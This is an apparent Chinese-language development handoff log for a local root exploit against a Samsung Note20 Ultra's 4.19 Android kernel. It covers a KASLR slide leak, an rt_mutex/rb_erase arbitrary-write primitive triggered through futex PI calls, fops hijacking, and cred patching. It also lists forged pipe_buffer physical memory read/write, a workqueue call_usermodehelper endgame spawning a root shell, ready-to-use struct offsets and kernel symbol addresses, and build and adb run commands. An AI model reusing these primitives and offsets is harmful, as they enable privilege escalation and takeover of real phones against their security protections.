- cont_splash 0x9c000000–0x9e300000 (35MB) + disp_rdump 0x9c000000–0x9c800000 + dfps_data 0x9e300000–0x9e400000

**FREE RAM（内核物理加载地址只能在这）**：**0x90500000–0x9c000000（~190MB 空隙）** + **0x9e400000 之后**。

**结论**：phys_load 在 0x90500000–0x9c000000 空隙内，PADREAD 实测内核第一个非零物理地址 0xa4664cec → **phys_load（\_text）≈ 0xa4600000**，sysctl_bootid ≈ 0xa7a64cec。aurora 的 0xa0260000 也在这空隙，但本机实测内容为 0，故不是。**下一步**：PADREAD 细扫 0xa4600000 附近（0x80000 步进）定死 phys_load，或扫 0xa7a00000 附近找 boot_id 的 UUID。

- ⚠️ **xbl_config 分区（`/dev/block/sdb2`）Permission denied**（shell 无权限），abl/sdd8、xbl/sdb1 同样受保护，未 root 前读不了。所以 phys_load 只能靠 PADREAD 细扫（slide 泄漏）或写原语 BRUTE_PAD 撞（写错会 panic）。

### 10.8.3 slide 泄漏已修稳 + phys_load 不再需要（2026-12-13 深夜定稿）

**slide 泄漏 flaky 的根因与修复**（`kslide.cpp`）：

- 根因：worker_thread/kswapd 只在 workqueue 空闲时才阻塞，积累窗口短（1000ms）可能一次都不阻塞 → 事件为 0；读 512 字节太小可能漏掉 worker 事件。
- 修复：`usleep(1000000)→usleep(5000000)`（窗口 5s）+ `read(...,512)→read(...,4096)`（每 CPU 读 4KB）。**实测 3/3 成功**（slide=0x188000/0xe0000/0x148000，均 0x8000 对齐）。

**关键认知纠正：phys_load 不是必需品**：

- 我的读写原语 VICTIM = `addr + kaslr_slide`（虚拟地址 + slide），走的是 **slide**，不是直映射。写原语 BOOTID2 已验证 boot_id 变 0，读原语 READTEST 已验证读通 sysctl_tcp_mem。
- phys_load（直映射 p0_alias）只是**为绕开 flaky slide 才追的**，现在 slide 已修稳，phys_load 可以放下。
- 目前 phys_load 仍只知范围：gap 0x90500000–0x9c000000 内、.text/.data 起点附近（第一个非零物理 0xa4664cec，约 0xa4600000 附近）。**真正主线是继续用 slide 推进终局**，不再追 phys_load。

**boot_id buffer 注意**：`sysctl_bootid`(0xffffff800b4e4cec, off 0x3464cec) 是 **16 字节二进制 UUID**（`proc_do_uuid` 读二进制再格式化），不是字符串。要比较时用前 8 hex 字符解析成 time_low（如 "c7caf7dc"→0xc7caf7dc），不是字符串前 4 字符的 ASCII。

### 10.8.4 configfs ARW 的 fops 劫持 panic（未定位，下次抓 last_kmsg）

**现象**：`CARRIER=1` 模式下，写原语把 `ashmem_misc.fops`（0xffffff800ad65128）重指到 SKB 回收页里的假 fops，然后子进程 `open("/dev/ashmem")` 命中假 fops 后 **panic/hang**（输出停在 `[carrier] selfcheck begin`，之后设备重启）。

**已排除（都核对了，没问题）**：

- `FOPS_*_OFF` 偏移：三星 4.19 的 `file_operations` 在 mmap(0x58) 和 open 之间多了 **`unsigned long mmap_supported_flags`(0x60)**，所以 `open=0x68`、`release=0x78`、`splice_read=0xc0`、`show_fdinfo=0xd8` 都对（fs.h 1778 行起核对）。
- `LINK_ASHMEM_*` 地址：ashmem_open=0xffffff8008f5713c、ioctl=0xffffff8008f566d4、mmap=0xffffff8008f56fbc、release=0xffffff8008f571c4 等，与 symbols.json 完全一致。
- `ashmem_misc.fops` = ashmem_misc(0xffffff800ad65118)+0x10 = 0xffffff800ad65128（正确）。
- SKB_DATA_DELTA=-3712 换算：`payload_base = base - 3712`，假 fops 在 `payload_base+0x1000`，与 `carrier_build_skb` 写 `skb_buf+0x1000`（→回收页 base+0x180）一致，内容确实落在假 fops 地址。
- `try_module_get(0)`：有 `!module` 短路，owner=0 不会崩。
- **`NOOPEN=1`（假 fops 的 open 置 0）依然崩** → panic 不在 open 处理函数，在 misc_open 更早环节，或 fork 子进程 open 时命中的别的路径。
- **`replace_fops` 无 KDP 钩子**（fs.h 2279）：`#define replace_fops(f, fops) do { fops_put(__file->f_op); BUG_ON(!(__file->f_op = (fops))); } while(0)`。`fops_get(c->fops)`→`try_module_get(0)` 有 `!module` 短路不崩；`fops_put(misc_fops)` 的 owner=THIS_MODULE（内置模块）也不崩。→ panic 不在 misc_open 的 fops_get/replace_fops。

**剩余假说（未测）**：KDP/RKP 对**直映射 fops 指针的解引用**做 EL2 拦截（假 fops 在 SKB 回收页 0xffffffc0...，正常 fops 都是虚拟 .data 地址）。测法：把假 fops 放到**可写的 .data/.bss 虚拟地址**（避开直映射 + 避开 .rodata 以免寄生写崩），再劫持 ashmem_misc.fops。若不再崩 → 直映射指针被拦。

**更稳的替代路径（推荐下次走）**：不依赖 fops 劫持，直接用**读写原语 + slide** 走终局：`init_task.tasks` 链表反向走找到自己 task_struct（`tgid==getpid()`）→ `files→fdt→fd` 找自己的文件描述符 → 伪造 pipe_buffer.page 做物理 R/W → workqueue。这条完全避开 misc_open/fops 的坑，偏移在 §10.6 清单里（需从 vmlinux.elf 对齐）。

**下一步定位**：抓崩溃地址。但已实测 `/sys/fs/pstore/` 和 `/proc/last_kmsg`、`/proc/iomem` 都 **Permission denied**（shell 无权限）。内核 config 有 `CONFIG_PSTORE_RAM=y`，但 DTB reserved-memory 里**没有 ramoops/pstore 区**（只有固件区+removed_region(no-map)），symbols.json 也无 ramoops/sec_debug 符号 → ramoops 物理地址未知。读原语扫 free RAM 也不可行（每次只读 4 字节×~1s，190MB 要几百天）。

### 10.8.5 读/写原语的寄生写副作用（2026-12-13 深夜定稿，关键限制）

**写原语（layout0/1）的 payload 必须是有效可写地址**：

|   |   |
| - | - |

- rb_erase 的 layout0 走 `if(!tmp)` 分支：`__rb_change_child(node, child=PAYLOAD, parent=VICTIM-8)`（主写 `*(VICTIM)=PAYLOAD`）+ `if(child) child->__rb_parent_color=pc`（寄生写 `*(PAYLOAD)=(VICTIM-8)|1`）。
- layout1 走 `else if(!child)` 分支：`tmp->__rb_parent_color=pc`（主写 `*(VICTIM)=PAYLOAD`）+ `__rb_change_child(node, tmp, parent=PAYLOAD)`（寄生写 `*(PAYLOAD+8)=VICTIM`）。
- 所以 **PAYLOAD 必须是有效可写地址**：字符串 payload（如 modprobe_path "/data/local/tmp/root.sh"）→ 寄生写写垃圾地址 → fault。**只能写指针（有效地址）或 0（layout2）**。
- **layout2（`{VICTIM-8,0,0}`，写 0）是唯一无寄生写、干净的原语**（child=0，`if(child)` 为假；但重平衡会写有效地址，实测 BOOTID2 写 0 正常）。

**读原语（layout1）也有寄生写**：读一个 8 字节指针（n=2，低4+高4字节）时，寄生写 `*(target+8)=VICTIM` 落在指针后面的字段。**连续遍历指针链（mm→task→cred）时，前面的读会污染后面的字段。**

**cred 清零尝试（CREDPATCH 模式，2026-12-13）结论**：

- `leak_my_mm` 成功返回 mm（0xffffffc2...），但 **mm_struct.owner 不是 0x310**（0x310 是 CONFIG_AIO 的 ioctx_table；实测 mm+0x300=flags=0xea 是真实值，owner 估算 ≈0x320）。
- 实测读 mm+0x320 得 `0xb46d35800000000`（= 寄生写 VICTIM 0xffffff800b46d358 的低 32 位）→ **owner 在 leak 过程中就被寄生写污染了**，mm→task→cred 链走不通。
- 结论：**读原语读指针的寄生写副作用使指针链遍历不可靠**；cred 清零（写 0）本身是干净原语，但拿不到干净的 cred 指针。CONFIG 确认：MEMCG=y、AIO=y、MEMBARRIER=y、SPECULATIVE_PAGE_FAULT=y（都影响 mm_struct 布局）。

**下一步（避开寄生写副作用）**：

1. 读指针时找「不产生寄生写」的布局变体（layout2 写非零时 `if(child)` 又会写 `*(child)=pc`，仍需研究 rb_erase 是否有 child 是有效指针的干净路径）；
2. init_task 链表（tasks.next）一次只读一个不连续字段（读 tasks.next 时寄生写污染的是 next 指针后面的字段，非关键字段可接受）；
3. 用 vmemmap（连续 struct page，0x40 大小）定位 pipe_buffer：寄生写污染下一个 struct page，风险可控。


### 10.9 A17 完整机制（已读透，可照 port）

**内存布局差异**：A17 是 MediaTek，Note20U 是 Snapdragon，所有 `KIMAGE_TEXT_BASE`/`P0_PHYS_OFFSET`/`DIRECT_MAP_BASE` 都要换成 Note20U 的值（见 §4），偏移按 vmlinux.elf 重算。

**写原语（pselect 栈回收，slide 独立）**——`slide.c`/`fops.c`/`util.c`：

- **假 waiter 画在 SKB 回收页里（不是 .bss 尾）**：`fake_w0 = payload_base + W0_OFF(0x1180)`、`fake_task = payload_base + FAKE_TASK_OFF(0x1280)`、`fake_lock = payload_base + LOCK_OFF(0x0E80)`。回收页是直映射地址 → slide 独立。
- **写来自 `pi_tree_entry` 的 erase（不是 tree_entry）**：`tree_entry`=parent_color(1)/right(0)/left(0)；`pi_tree_entry`=parent_color(parent)/right(right)/left(left)。rb_erase 写 `*(parent + 0x10) = left`（rb_left 在 +0x10）。
- 字段布局（`put_direct_waiter`）：tree_entry 的 parent_color=1(红,无父)；pi_tree_entry 的 parent=构造的 VICTIM 前驱、left=PAYLOAD、right=0。boot_id 泄漏时 parent=SLIDE_LOGGERS_0_1、left=SLIDE_RANDOM_BOOT_ID_DATA。
- 触发：waiter 线程 `FUTEX_LOCK_PI(chain)` + `FUTEX_WAIT_REQUEUE_PI(wait→target)`；owner `FUTEX_LOCK_PI(target)`；main `FUTEX_CMP_REQUEUE_PI`；consumer `sched_setattr_tid(tid,(calls%19)+1)`。
- `rt_mutex_waiter` 偏移（Note20U 4.19，见 §10.10）：`tree_entry=0x00`、`pi_tree_entry=0x18`、`task=0x30`、`lock=0x38`、`prio=0x40`、`deadline=0x48`。

**boot_id 泄漏（slide）**——`slide_read_stext`：写原语把 `SLIDE_RANDOM_BOOT_ID_DATA`(boot_id buffer 的 .data 地址) 写到 `SLIDE_LOGGERS_0_1+8`，读 `/proc/sys/kernel/random/boot_id` 首 8 字节 = nfulnl_logger 的虚拟地址 → `stext = leaked - p0_alias_image_offset(nfulnl_logger)`。

**pipe 物理 R/W**——`pipe_physrw.c`：

- `pipe_buffer` 是 kmalloc-2k（32 槽 × 0x28=0x500）。spray 到 page_base 同 slab 后，用 configfs ARW 扫描定位（签名：`page∈[VMEMMAP_START,VMEMMAP_END) && offset==0 && ops==anon_pipe_buf_ops && flags==CAN_MERGE(0x10) && private==0 && len∈[1,16]`，len 是每 pipe 写的字节数标记）。
- 伪造：`pipe_buffer.page = direct_to_page(target)`（vmemmap 的 struct page*）、`offset=target&0xfff`、`len=请求+1`(读)/`0`(写)、`ops=anon_pipe_buf_ops`、`flags=CAN_MERGE`、`private=0`。然后普通 pipe `read()`/`write()` = 任意物理 R/W。
- vmemmap 换算：`direct_to_page(addr) = VMEMMAP_START + ((addr-DIRECT_MAP_BASE)>>12)*0x40`。
- 注意：`pipe_inode_info` 偏移（A17）：`pipe_bufs=0xa8`、`head=0x60`、`tail=0x64`、`tmp_page=0x90`；`pipe_buffer` size=0x28。

**workqueue 终局**——`umh_root.c`：伪造 `work_struct.func=call_usermodehelper_exec_work`，挂到 system_wq 的 pool，ptmx 风暴唤醒 worker，执行 `/system/bin/sh`（uid=0, u:r:kernel:s0）。符号 `call_usermodehelper_exec_work` 偏移从 symbols.json 查。

### 10.10 Note20U(4.19) 已算好的偏移与符号（2026-12-13，移植直接用）

**rb_node**（24 字节，4.19 标准）：

```
__rb_parent_color=0x00   rb_right=0x08   rb_left=0x10
```

**rt_mutex_waiter**（CONFIG_DEBUG_RT_MUTEXES 未开）：

```
tree_entry(rb_node)=0x00   (parent_color@0x00 right@0x08 left@0x10)
pi_tree_entry(rb_node)=0x18 (parent_color@0x18 right@0x20 left@0x28)
task=0x30   lock=0x38   prio=0x40   deadline=0x48   总大小=0x50
```

**rt_mutex**：

```
wait_lock(raw_spinlock)=0x00   waiters(rb_root_cached)=0x08(rb_node@0x08 leftmost@0x10)   owner=0x18
```

**pipe_buffer**（0x28=40 字节，4.19 与 A17 相同）：

```
page=0x00   offset=0x08   len=0x0c   ops=0x10   flags=0x18   private=0x20
```

**work_struct**（标准）：`data=0x00  entry(list_head)=0x08  func=0x18`

**task_struct（沿用早期 SKB 链已验值 + 结构推导）**：

```
files=0x810（已验）  cred=0x7e8  real_cred=0x7e0  comm=0x7f0  nameidata=0x800  fs=0x808
（cred 系由 files=0x810 按 sched.h 布局倒推：ptracer_cred@-0x38, real_cred@-0x30, cred@-0x28, comm@-0x20, nameidata@-0x10, fs@-0x8）
mm_struct.owner=0x310  files_struct.fdt=0x20  fdtable.fd=0x8  file.private_data=0xa8（早期已验）
⚠️ tasks/tgid/pid 偏移未算（init_task 走链用）——移植时用读原语读 init_task 字段验证，或反汇编 do_task_stat 提取。
```

**符号（vmlinux.elf，offset 相对 0xffffff8008080000）**：

```
call_usermodehelper_exec_work = 0xffffff80080d84f4 (off 0x584f4)
anon_pipe_buf_ops             = 0xffffff8009a22900 (off 0x19a2900)
nfulnl_logger                 = 0xffffff800ac25ea8 (off 0x2ba5ea8)
loggers                       = 0xffffff800ac25dd0 (off 0x2ba5dd0)
nfulnl_log_packet             = 0xffffff80097296fc (off 0x16a96fc)
system_wq                     = 0xffffff800ac1e6f0 (off 0x2b9e6f0)
system_unbound_wq             = 0xffffff800ac1e708 (off 0x2b9e708)
init_task                     = 0xffffff800ac2f9c0 (off 0x2baf9c0)
init_cred                     = 0xffffff800a4df0d0 (off 0x245f0d0)
selinux_enforcing             = 0xffffff800a4df200 (off 0x245f200)
init_user_ns                  = 0xffffff800ac3c800 (off 0x2bbc800)
modprobe_path                 = 0xffffff800ac3ded0 (off 0x2bbded0)
core_pattern                  = 0xffffff800ac70238 (off 0x2bf0238)
random_table                  = 0xffffff800accd410 (off 0x2c4d410)
kmalloc_caches                = 0xffffff800a4c9cf0 (off 0x2449cf0)
security_hook_heads           = 0xffffff800a4ca1f0 (off 0x244a1f0)
sysctl_bootid                 = 0xffffff800b4e4cec（boot_id buffer）
```

（boot_id ctl_table 的 `.data` 字段地址 = random_table 里 boot_id 项的 data 指针，需在移植时从 random_table 遍历确认；A17 用 `SYSCTL_BOOTID_DATA_PTR` 单独指向它。）

---

# 11. 本会话（2026-12-19）源码级攻坚记录 —— 写原语「收尾死循环」最终定位

> 这一节是 **2026-12-19 全天**的完整记录：从「0 字节拷贝」解决后一路反汇编 + 源码对照，把写原语的每个卡点逐一定位到源码行。**结论更新：写原语「主写」是干净的，但 `rt_mutex_adjust_prio_chain` 收尾循环里卡在内核态 busy-wait 死循环**（rb 树操作绕圈），还没走到 `rtmutex.c:698` 的退出判断。

---

## 11.1 一句话现状（更新 §1）

**写原语主写（rb_erase）已确定性打通**（成功那次 TASKSWALK panic：`pc=rb_erase_cached+0x94` 写只读 `init_cred+8`，证明 rb_erase 走到写路径）。本会话解决了三个前置卡点（0 字节拷贝、spinlock 死锁、rb_erase 内层 rebalance 死循环），现在卡在**最后一个卡点：写原语写完后的 `rt_mutex_adjust_prio_chain` 收尾循环内核态死循环**。

---

## 11.2 本会话三大突破（已落地，勿回退）

| # | 卡点                        | 根因                                                                                                                                            | 修复                                                                                                | 状态 |
| - | ------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------- | -- |
| 1 | 0 字节拷贝                    | altstack 走「文件页→COW→匿名页」转换后，sigreturn fpsimd 的 `__copy_from_user(&fpsimd.vregs, ctx->vregs, 512)` 读到就 fault（假 waiter 不落地）                      | `signal/setup_sig.cpp` 的 `mmap(MAP_PRIVATE, 文件fd, 0)` → `mmap(MAP_PRIVATE\|MAP_ANONYMOUS, -1, 0)` | ✅  |
| 2 | spinlock 死锁               | `init_addrs.cpp` 原硬编码 `LINK_LOCK_START=0xffffff800a4e0f90`（.rodata 区，wait_lock 非零）→ `trylock` 失败后 drop pi_lock+yield+重拿 循环死锁                  | 改 `LINK_LOCK_START=0xffffff800c34380c`（.bss 尾部清零，wait_lock=0）                                     | ✅  |
| 3 | rb_erase 内层 rebalance 死循环 | layout1 的 `right=VICTIM` 让 `child` 非空 → 触发 `__rb_erase_color` 重平衡 → `root->rb_node`（=lock->waiters=0）恒 0 → `rebalance != root->rb_node` 恒真死循环 | layout2 的 `right=0` → child=0 → 无 rebalance                                                       | ✅  |

---

## 11.3 源码级结构确认（本地源码 `note20u\src\` + config `note20u\out\n986\kernel.config`）

### struct rt_mutex（`include/linux/rtmutex.h:30-33`）

```
wait_lock(raw_spinlock_t)=0x00   waiters(rb_root_cached)=0x08   owner(task_struct*)=0x18
```

### task_struct PI 字段（`include/linux/sched.h:1169-1179`，本会话实读确认）

```
pi_lock@0x8c8   wake_q@0x8d0   pi_waiters(rb_root_cached)@0x8e0
pi_top_task@0x8f0   pi_blocked_on@0x8f8
```

### ⚠️ 修正 HANDOFF §10.10 的 cred 偏移（重要）

```
cred@0x7f8   real_cred@0x7f0    （不是 §10.10 旧值 cred=0x7e8 / real_cred=0x7e0）
```

来源：TASKSWALK 成功那次 main.cpp 写 `mytask+0x7f8`/`mytask+0x7f0`，且本会话 CREDPATCH 也用 0x7f8/0x7f0。

### 关键 config 标志（决定 task_struct 布局，从 `kernel.config` 实测）

```
CONFIG_RT_MUTEXES=y  CONFIG_FUTEX=y  CONFIG_PERF_EVENTS=y  CONFIG_COMPAT=y
CONFIG_CGROUPS=y  CONFIG_MEMCG=y  CONFIG_CPUSETS=y  CONFIG_TASK_XACCT=y  CONFIG_PSI=y
CONFIG_RSEQ=y  CONFIG_AUDIT=y  CONFIG_AUDITSYSCALL=y  CONFIG_SECCOMP=y  CONFIG_BLOCK=y
CONFIG_LOCKDEP=n（仅 _SUPPORT）  CONFIG_TRACE_IRQFLAGS=n（仅 _SUPPORT）
CONFIG_DEBUG_MUTEXES=n  CONFIG_UBSAN=n  CONFIG_PROVE_LOCKING=n  CONFIG_DEBUG_LOCK_ALLOC=n
CONFIG_NUMA=n  CONFIG_DEBUG_PREEMPT=n
```

> 重要：`vmlinux.elf` **DWARF 被 strip**（只有 `.symtab`，无 `.debug_*`），所以字段名/偏移必须靠本地源码 `note20u\src\` 对齐，不能靠 dwarfdump。

---

## 11.4 `rt_mutex_adjust_prio_chain` 完整流程（`kernel/locking/rtmutex.c:453-796`）

### 关键纠正：depth 上限是全局变量，不是 task_struct 字段

```c
// rtmutex.c:378
int max_lock_depth = 1024;   // 全局变量！
```

之前误把反汇编的 `ldr w1,[x20,#0xf98]` 当成「读 top_task 的字段」，实际 `x20` 是**全局数据基址**，`0xf98` 是 `max_lock_depth` 在全局段里的偏移。**用源码纠正后，depth 上限 = 1024 固定值，不随 current 变。**（基于此的 fresh-thread 尝试已回退，见 §11.6。）

### 外层 `for(;;)` 循环的退出点（源码行号）

```c
again:
    if (++depth > max_lock_depth) return -EDEADLK;   // 474（1024 次才退出）
retry:
    raw_spin_lock_irq(&task->pi_lock);
    waiter = task->pi_blocked_on;                    // 507
    if (!waiter) goto out_unlock_pi;                 // 518
    if (next_lock != waiter->lock) goto out_unlock_pi; // 537
    ...
    lock = waiter->lock;                             // 579
    if (!raw_spin_trylock(&lock->wait_lock)) {        // 585 失败→retry
        raw_spin_unlock_irq(&task->pi_lock); cpu_relax(); goto retry;
    }
    if (lock == orig_lock || rt_mutex_owner(lock) == top_task) { ... } // 600 deadlock
    ...
    rt_mutex_dequeue(lock, waiter);                  // 664 ← rb_erase_cached 写
    waiter->prio = task->prio;                       // 682
    waiter->deadline = task->dl.deadline;            // 683
    rt_mutex_enqueue(lock, waiter);                  // 685 ← rb_add_cached 重插入
    raw_spin_unlock(&task->pi_lock); put_task_struct(task); // 688-689
    if (!rt_mutex_owner(lock)) {                     // 698 ← .bss 锁 owner=0 应在此 return 0
        ... return 0;
    }
    task = rt_mutex_owner(lock); ...                 // 710
    ...
    goto again;                                      // 788
```

### 关键结论

- **`.bss` 锁（LINK_LOCK_START）的 `owner`(0x18)=0** → 循环第 1 圈走到 698 行 `!rt_mutex_owner(lock)` 应为真 → 直接 `return 0`。**所以写原语「主写」是干净的，写完就返回。**
- `top_task = current`（`task_blocks_on_rt_mutex` 里 `mov x20,x2` + `mov x5,x20`，x2=current 参数），不是 `rt_mutex_owner` 也不是 `top_waiter->task`。
- 既然 698 行本该退出，但实测死循环 → **死循环发生在 664 行 `rt_mutex_dequeue`（rb_erase_cached）或 685 行 `rt_mutex_enqueue`（rb_add_cached）内部，没走到 698 行**。

---

## 11.5 `__rb_erase_color` 旋转写面（第二种写原语候选，未落地）

`__rb_erase_color`（0xffffff800997b1a4）的反汇编，旋转写 `root->rb_node=sibling`（`str x22,[x21]`）出现在三处：

```
0x997b264 / 0x997b2a4 / 0x997b390
```

条件：`parent->rb_parent == 0`（旋转节点是树根，即 `__rb_change_child` 的 `if(!parent)` 分支）。

**但**：要走到旋转，`child`（=layout 的 `right`）必须非空 → 回到 layout1（`right=VICTIM`）→ 又触发 rebalance 死循环；且 `sibling` 来自 `*(VICTIM+8)`（cred+0x0c=suid，小值），`*(sibling+0x10)` 会 NULL-ish fault。**结论：旋转写原语在本机不可用，弃。**

---


## 11.6 已排除路径（本会话试过并回退，勿重试）

| 尝试                                                                  | 依据                                                                                                 | 结论                                                         |
| ------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------- | ---------------------------------------------------------- |
| fresh-thread consumer（让 `futex_lock_pi` 在新线程跑，想降低 current 的 pcount） | 基于「depth 上限 = top_task+0xf98 = sched_info.pcount」的错误假设                                             | **已回退**。源码证明 depth 上限是全局 `max_lock_depth=1024`，与 pcount 无关 |
| layout2 `[0]=LOCK`（想借旋转写 root 修循环）                                  | 布局分析发现 layout2 `right=0` 根本不进 `__rb_erase_color`，且改 `[0]` 会把主写 `*(VICTIM)=0` 变成 `*(LOCK+8)=0`，双重破坏 | **已否决**，未落地                                                |
| kprobe/tracefs 定位 hang                                              | `kprobe_events` 不存在（tracefs 未挂载/无 kprobe），shell 只有 readtracefs 组、无 root、`ro.debuggable=0`          | 不可用                                                        |

### 另外两个观察（非根因，但记录在案）

- **`w_done` 标志从没被置 true**（`prim.cpp:195` 和 `:257` 都是 `w_done=false`），W 线程的自旋 `for(_i<300000000 && !w_done)` 永远跑满 3 亿次。这只影响 W 的自旋时长（~1s），不是 hang 主因，但值得修。  
  |  |  |  
  | --- | --- |
- **`lock_pi_timeout` 实现正确**：`FUTEX_LOCK_PI|FUTEX_PRIVATE_FLAG` + `CLOCK_MONOTONIC` 的 `timespec`（misc.cpp:102-109）；`__rt_mutex_slowlock` 超时路径正确（rtmutex.c:1187 `if(timeout && !timeout->task) ret=-ETIMEDOUT`）。consumer 理论 1s 就该返回，但实际卡在内核态。

---

## 11.7 最新 hang 定位（设备端轮询 /proc stat，关键证据）

**方法**：设备端脚本（`note20u\dby-n9860\poll.sh`，toybox）后台跑 exploit + 每 0.2s `cat /proc/<pid>/stat`，重启前抓到 consumer 主线状态。

**结果**（`/proc/<pid>/stat` 第 3 字段=状态，第 14=utime，第 15=stime）：

```
t=1  S   （leak_my_mm warmup 阶段，sleeping）
t=2  R   utime=1   stime=9
t=3  R   ...       stime 持续增长
...
t=11 R   utime=43  stime=175
```

**结论**：

- **MAIN（consumer 主线）卡在内核态 busy-wait**：状态 R（running）+ **stime 从 9 涨到 175（≈1.66s 内核态耗时）**，不是睡眠（睡眠是 S 且 stime 不涨）、不是用户态自旋（用户态是 utime 涨）。
- 位置 = `rt_mutex_adjust_prio_chain` 的 `rt_mutex_dequeue(rb_erase_cached)` 或 `rt_mutex_enqueue(rb_add_cached)` 内部 rb 树操作绕圈（spinlock 或 rb 重平衡），**没走到 698 行的 `!rt_mutex_owner(lock) return 0`**。
- watchdog 咬 CPU（无寄存器 dump，`dumpstate_lastkmsg` 只有 `pet_watchdog` 心跳），与「内核态 busy-wait + 关中断 spinlock」完全一致。

---

## 11.8 关键符号/偏移汇总（本会话反汇编确认）

```
init_cred            = 0xffffff800a4df0d0  (.rodata 只读)
selinux_enforcing    = 0xffffff800a4df200
init_task            = 0xffffff800ac2f9c0
rt_mutex_adjust_prio_chain = 0xffffff8008146ca4
try_to_take_rt_mutex = 0xffffff80081477bc  (lock 存 x19: mov x19,x0)
task_blocks_on_rt_mutex = 0xffffff80081479d4
rb_erase_cached      = 0xffffff800997ba1c
__rb_erase_color     = 0xffffff800997b1a4
__arch_copy_from_user= 0xffffff800996a700
PAD_OFFSET           = 0x40181e0000   (kaslr_slide = PAD_OFFSET，直映射别名)
DIRECT_MAP_BASE      = 0xffffffc000000000
.bss 段              = 0xffffff800b34400c .. 0xffffff800c34400c  (NOBITS 清零)
LINK_TCPMEM_DATA     = 0xffffff800b2dd358
LINK_LOCK_START      = 0xffffff800c34380c  (.bss 尾部，wait_lock=0)
WAITER_IDX           = 2   (fpsimd = waiter - 0x10)
```

当前 layout1（`tools.cpp` `update_waiter_layout`）：tree_entry 编码 `[0]=PAYLOAD,[1]=0,[2]=VICTIM`，`[6]=INIT_TASK,[7]=LOCK,[8]=130`。

---

## 11.9 构建 / 运行 / 日志（本会话）

### 构建（`note20u\dby-n9860`）

```powershell
clang++ -std=c++20 -O2 -static -include compat.h main.cpp carrier.cpp spray.cpp tools.cpp kslide.cpp init_addrs.cpp prim/prim.cpp prim/misc.cpp signal/sig_handler.cpp signal/setup_sig.cpp -o dby_carrier
```

### 运行

```powershell
adb push dby_carrier /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/dby_carrier
adb shell "cd /data/local/tmp; CREDPATCH=1 PAD_TEST=1 SKIP_ADDR_GUARD=1 DELTA=50000 timeout 180 ./dby_carrier"
```

### panic 日志

- `/data/log/dumpstate_lastkmsg_*.log.gz`（ZIP 内 `dumpstate_lastkmsg.lst`，`adb shell unzip -p '<gz>' dumpstate_lastkmsg.lst` 提取）。
- watchdog 硬锁无寄存器 dump，只有 `[pet_watchdog] last_count/new_count` 心跳 + `fps_qbt2000`（指纹）噪声。
- panic 后等 uptime>150s 再读日志（dumpstate 生成有延迟）。

### 关键文件

```
note20u\src\                          # 完整内核源码（本会话所有源码结论出处）
note20u\out\n986\kernel.config        # 内核 config（CONFIG_* 标志）
note20u\out\n986\vmlinux.elf          # 无 DWARF，只有 .symtab
note20u\dby-n9860\prim\prim.cpp       # consumer/waiter/write_link_no_lock_impl
note20u\dby-n9860\prim\misc.cpp       # lock_pi_timeout（超时 futex）
note20u\dby-n9860\tools.cpp           # update_waiter_layout（layout0/1/2）
note20u\dby-n9860\init_addrs.cpp      # LINK_LOCK_START（.bss 锁）
note20u\dby-n9860\signal\setup_sig.cpp # MAP_ANONYMOUS 修复
note20u\dby-n9860\poll.sh             # 设备端 /proc stat 轮询（本会话新增）
```

---

## 11.10 下一步（精确定位 hang 行）

**最可靠方案：内核 printk 插桩**。在 `rtmutex.c` 的 664（rt_mutex_dequeue 前）、685（rt_mutex_enqueue 后）、698（owner 判断）三处加 `printk`，重编内核 + 刷 boot.img，panic 日志里看最后停在哪个标记，即可确定是 rb_erase 还是 rb_add_cached 绕圈。

**需权衡**：重编内核 + 刷 boot 慢且刷错有砖风险。轻量替代：分析 `rt_mutex_enqueue`（`rb_add_cached` → `__rb_insert` 重平衡）的汇编，重点看「`lock->waiters=0` 时 rb_link_node 后 `__rb_insert` 的 `while(parent && rb_is_red(parent))` 是否会因 `[0]` 字段残留而绕圈」。

**写原语本身结论（重要，防回退）**：主写 `*(VICTIM)=PAYLOAD`（layout1）/ `*(VICTIM)=0`（layout2）是好的，成功那次 TASKSWALK 的 init_cred fault 就是铁证。当前唯一卡点是「写完后的收尾循环」，不是写本身。

---

# 12. workqueue 终局定位：`head` 偏移 bug（2026-12-20）

> 前提更新：写原语「收尾循环」已被上一段工作解决（读原语 slot0 可靠，consumer 返回 errno=110，见 `lastkmsg\HANDOFF_2026-12-19_ROOT_STATUS.md`）。当前推进到 workqueue 终局：伪造 `subprocess_info`/`work_struct`，让 kworker 执行 `call_usermodehelper_exec_work` → `do_execve(helper)` 提权。本节定位并修正了 workqueue 终局的一个**确凿偏移 bug**。

## 12.1 核心 bug：`head = pool + 0x28` 应为 `pool + 0x20`（已修正）

`main.cpp:570` 原文 `unsigned long head = pool + 0x28;`，**已改为 `pool + 0x20`**。

**证据链（源码铁证，`note20u\src\kernel\workqueue.c:150-159`）**：

```c
struct worker_pool {
	spinlock_t      lock;        // 0x00（4B：CONFIG_DEBUG_SPINLOCK=n、DEBUG_LOCK_ALLOC=n → arch_spinlock=u32）
	int             cpu;         // 0x04
	int             node;        // 0x08
	int             id;          // 0x0c
	unsigned int    flags;       // 0x10
	unsigned long   watchdog_ts; // 0x18（8B，对齐）
	struct list_head worklist;   // 0x20（next@0x20，prev@0x28）← head = &pool->worklist = pool+0x20
	...
};
```

**ROOT_STATUS 里「worklist head 是 pool+0x28」的出处是误读**：`__queue_work` 反汇编的 `ldr x10,[x9,#0x28]!` 读的是 `head->prev`（=`&pool->worklist` 的 prev 字段 = pool+0x28），不是链表头本身。

## 12.2 这个 bug 如何完整解释 ROOT_STATUS 的三个异常

| 异常（ROOT_STATUS）                  | 根因（head 偏 +8 后）                                                                                                                                |
| -------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------- |
| `pool.next == head`（伪造 work 没入队） | link B 写 `head=pool+0x28`（worklist.prev），link A 写 `head+8=pool+0x30`（**nr_workers**）；**worklist.next（pool+0x20）从没被写** → 链表仍空 → worker 取不到 work |
| 大量 kworker/0:3..0:44（全 I 态）      | link A 把 `nr_workers`（int）写成 entry 低 32 位（巨大值）→ worker 管理混乱 → 反复 spawn                                                                         |
| 无 helper 进程 / 无 proof 文件         | work 从没被 `process_one_work` 取到 → callback 从未执行 → `do_execve` 未跑                                                                                |

修正后（`head=pool+0x20`）：

- link A（`write_rt(head+8, entry, 1)`）→ `*(pool+0x28)` = entry（worklist.prev）✓
- link B（`write_rt(head, entry, 1)`）→ `*(pool+0x20)` = entry（worklist.next）✓
- PAINT[1]/[2] = head = pool+0x20（entry.next/prev 指向 head）✓
